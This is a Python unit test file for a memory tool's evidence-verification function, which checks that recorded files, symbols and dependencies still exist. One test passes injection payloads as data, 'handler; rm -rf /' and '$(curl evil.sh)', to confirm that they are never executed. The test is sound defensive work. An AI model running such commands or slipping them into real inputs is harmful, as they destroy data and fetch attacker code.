import os
import subprocess
import tempfile
import unittest

from memorymcp import evidence


class EvidenceTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = self.tmp.name
        with open(os.path.join(self.root, "app.py"), "w", encoding="utf-8") as fh:
            fh.write("def handler():\n    return 1\n")
        with open(os.path.join(self.root, "requirements.txt"), "w", encoding="utf-8") as fh:
            fh.write("flask==3.0\n")

    def tearDown(self):
        self.tmp.cleanup()

    def test_file_and_symbol_present(self):
        v = evidence.verify([{"file": "app.py", "symbol": "handler"}], self.root)
        self.assertEqual(v["status"], "ok")

    def test_missing_file_is_stale(self):
        v = evidence.verify([{"file": "gone.py"}], self.root)
        self.assertEqual(v["status"], "stale")

    def test_missing_symbol_is_stale(self):
        v = evidence.verify([{"file": "app.py", "symbol": "nope"}], self.root)
        self.assertEqual(v["status"], "stale")

    def test_dep_present(self):
        v = evidence.verify([{"dep": "flask"}], self.root)
        self.assertEqual(v["status"], "ok")

    def test_no_evidence_is_insufficient(self):
        v = evidence.verify([], self.root)
        self.assertEqual(v["status"], "insufficient")
        self.assertEqual(v["message"], "insufficient evidence")

    def test_memory_text_is_never_executed(self):
        """A malicious symbol/dep must be treated as a string, never run."""
        calls = []
        orig_run, orig_system = subprocess.run, os.system
        subprocess.run = lambda *a, **k: calls.append(("run", a)) or (_ for _ in ()).throw(AssertionError("executed!"))
        os.system = lambda *a, **k: calls.append(("system", a)) or (_ for _ in ()).throw(AssertionError("executed!"))
        try:
            v = evidence.verify(
                [{"file": "app.py", "symbol": "handler; rm -rf /"},
                 {"dep": "$(curl evil.sh)"}],
                self.root,
            )
        finally:
            subprocess.run, os.system = orig_run, orig_system
        self.assertEqual(calls, [])
        # malicious symbol simply isn't found -> stale, not executed
        self.assertEqual(v["status"], "stale")


if __name__ == "__main__":
    unittest.main()
